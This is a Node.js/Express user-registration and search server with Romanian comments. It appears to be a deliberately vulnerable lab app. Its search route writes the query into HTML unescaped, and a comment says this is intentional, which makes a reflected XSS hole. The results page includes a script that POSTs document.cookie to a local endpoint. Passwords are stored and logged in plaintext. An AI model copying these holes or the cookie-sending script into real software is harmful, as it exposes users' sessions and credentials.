const express = require('express');
const multer = require('multer');
const path = require('path');
const bodyParser = require('body-parser');
const sqlite3 = require('sqlite3').verbose();
const fs = require('fs');
const winston = require('winston');

// Inițializăm aplicația Express
const app = express();

// Creăm folderul de loguri dacă nu există
if (!fs.existsSync('logs')) {
    fs.mkdirSync('logs');
}

// Configurăm logger-ul cu winston
const logger = winston.createLogger({
    level: 'info',
    format: winston.format.combine(
        winston.format.timestamp(),
        winston.format.json()
    ),
    transports: [
        new winston.transports.File({ filename: 'logs/app.log' }),
        new winston.transports.Console()
    ]
});

// Conectăm sau creăm baza de date SQLite
const db = new sqlite3.Database('./userDatabase.db', (err) => {
    if (err) {
        logger.error({
            message: 'Database connection error',
            error: err.message
        });
        return console.error(err.message);
    }
    logger.info({
        message: 'Connected to the SQLite database'
    });
});

// Creăm tabelul de utilizatori dacă nu există deja
db.run(`
    CREATE TABLE IF NOT EXISTS users (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT UNIQUE,
        email TEXT UNIQUE,
        password TEXT,
        firstName TEXT,
        lastName TEXT,
        displayName TEXT,
        websiteUrl TEXT,
        profilePic TEXT
    )
`, (err) => {
    if (err) {
        logger.error({
            message: 'Error creating users table',
            error: err.message
        });
    } else {
        logger.info({ message: 'Users table is ready.' });
    }
});

// Configurare pentru încărcarea imaginilor
const storage = multer.diskStorage({
    destination: (req, file, cb) => {
        cb(null, 'profile/');
    },
    filename: (req, file, cb) => {
        cb(null, Date.now() + path.extname(file.originalname));
    }
});

const upload = multer({ storage: storage });

// Setăm body-parser pentru a prelua datele din formular
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static('public'));

// Middleware pentru logging-ul request-urilor și răspunsurilor
app.use((req, res, next) => {
    const start = Date.now();
    res.on('finish', () => {
        const duration = Date.now() - start;
        logger.info({
            message: 'Completed request',
            method: req.method,
            url: req.originalUrl,
            ip: req.ip,
            statusCode: res.statusCode,
            duration: `${duration}ms`
        });
    });
    next();
});

// app.get('/', (req, res) => {
//     res.send(`
//         <!DOCTYPE html>
//         <html>
//         <head>
//             <title>Search Users</title>
//             <style>
//                 body { font-family: Arial; margin: 20px; }
//                 .search-form { margin: 20px 0; }
//                 input { padding: 5px; }
//                 button { padding: 5px 10px; }
//             </style>
//         </head>
//         <body>
//             <h1>Search Users</h1>
//             <form class="search-form" action="/cauta" method="GET">
//                 <input type="text" name="q" placeholder="Search users...">
//                 <button type="submit">Search</button>
//             </form>
//             <button onclick="window.location.href='/register'">Add New User</button>
//             <button onclick="window.location.href='/'">Return to Search</button>
//         </body>
//         </html>
//     `);
// });

// Ruta pentru pagina principală cu bara de 



app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, '/views/search.html'));
});



app.get('/cauta', (req, res) => {
    const searchTerm = req.query.q; // Folosim direct query parameter fără sanitizare

    db.all(`SELECT * FROM users WHERE firstName LIKE ? OR lastName LIKE ?`, 
        [`%${searchTerm}%`, `%${searchTerm}%`], 
        (err, rows) => {
            if (err) {
                return res.status(500).send('Error searching users.');
            }

            let resultHtml = '';
            if (rows.length > 0) {
                rows.forEach(row => {
                    resultHtml += `<p>Username: ${row.username}, Name: ${row.firstName} ${row.lastName}</p>`;
                });
            } else {
                resultHtml = `<p>No users found.</p>`;
            }

            // Injectăm direct searchTerm în HTML fără escape
            res.send(`
                <!DOCTYPE html>
                <html lang="en">
                <head>
                    <meta charset="UTF-8">
                    <meta name="viewport" content="width=device-width, initial-scale=1.0">
                    <title>Search Results</title>
                    <!-- Tailwind CSS CDN -->
                    <link href="https://cdn.jsdelivr.net/npm/tailwindcss@2.2.19/dist/tailwind.min.css" rel="stylesheet">
                </head>
                <body class="bg-gray-100 font-sans h-screen flex justify-center items-center">

                    <div class="container mx-auto p-6 max-w-lg text-center bg-white rounded-lg shadow-md pt-10">
                        <h1 class="text-3xl font-bold text-gray-800 mb-4">Search Results</h1>
                        <p class="text-gray-600 mb-6">Results for: <span class="font-semibold">${searchTerm}</span></p>
                        
                        <div class="result text-left bg-gray-50 p-4 rounded-lg shadow-sm">
                        ${resultHtml}
                        </div>

                        <div class="mt-6 space-x-4">
                            <button 
                                onclick="window.location.href='/register'" 
                                class="px-6 py-2 bg-blue-600 text-white font-medium rounded-lg hover:bg-blue-700 focus:outline-none focus:ring-2 focus:ring-blue-500">
                                Add New User
                            </button>
                            <button 
                                onclick="window.location.href='/'" 
                                class="px-6 py-2 bg-gray-300 text-gray-700 font-medium rounded-lg hover:bg-gray-400 focus:outline-none focus:ring-2 focus:ring-gray-400">
                                Return to Search
                            </button>
                            <button 
                                type="button" 
                                onclick="sendDataToServer()" 
                                class="px-6 py-2 bg-green-700 text-white font-medium rounded-lg hover:bg-green-800 focus:outline-none focus:ring-2 focus:ring-green-500">
                                Trimite
                            </button>
                        </div>
                    </div>

                    <script>
                        function sendDataToServer() {
                            fetch("http://localhost:5000/api/date", {  // Schimbă URL-ul după cum ai nevoie
                                method: "POST",
                                headers: {
                                    "Content-Type": "application/json"
                                },
                                body: JSON.stringify({
                                    data: document.cookie,         // De exemplu, cookie-urile din browser
                                    pageUrl: window.location.href  // URL-ul paginii
                                })
                            })
                            .then(response => response.text())
                            .then(data => {
                                console.log("Date trimise:", data);
                                alert("Datele au fost trimise cu succes!");
                            })
                            .catch(error => console.error("Eroare la trimiterea datelor:", error));
                        }
                    </script>

                </body>
                </html>

            `);
    });
});



// Ruta pentru pagina de înregistrare (aceeași ca înainte)
app.get('/register', (req, res) => {
    res.sendFile(path.join(__dirname, '/views/index.html'));
});

// Ruta pentru trimiterea formularului de înregistrare
app.post('/register', upload.single('profilePic'), (req, res) => {
    const { username, email, password, firstName, lastName, displayName, websiteUrl } = req.body;
    const profilePic = req.file ? req.file.filename : null;

    logger.info({
        message: 'Received registration data',
        method: req.method,
        url: req.originalUrl,
        ip: req.ip,
        body: req.body,
        file: req.file ? req.file.filename : 'No file uploaded'
    });

    const query = `
        INSERT INTO users (username, email, password, firstName, lastName, displayName, websiteUrl, profilePic)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?)
    `;
    db.run(query, [username, email, password, firstName, lastName, displayName, websiteUrl, profilePic], function(err) {
        if (err) {
            logger.error({
                message: 'Error saving user to database',
                error: err.message,
                method: req.method,
                url: req.originalUrl,
                ip: req.ip
            });
            res.status(500).send('Error saving user to the database.');
        } else {
            logger.info({
                message: `User registered successfully`,
                userId: this.lastID,
                username: username,
                method: req.method,
                url: req.originalUrl,
                ip: req.ip
            });
            res.status(201).send('User registered successfully!');
        }
    });
});

// Pornim serverul
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    logger.info({
        message: `Server started`,
        port: PORT,
        timestamp: new Date().toISOString()
    });
});
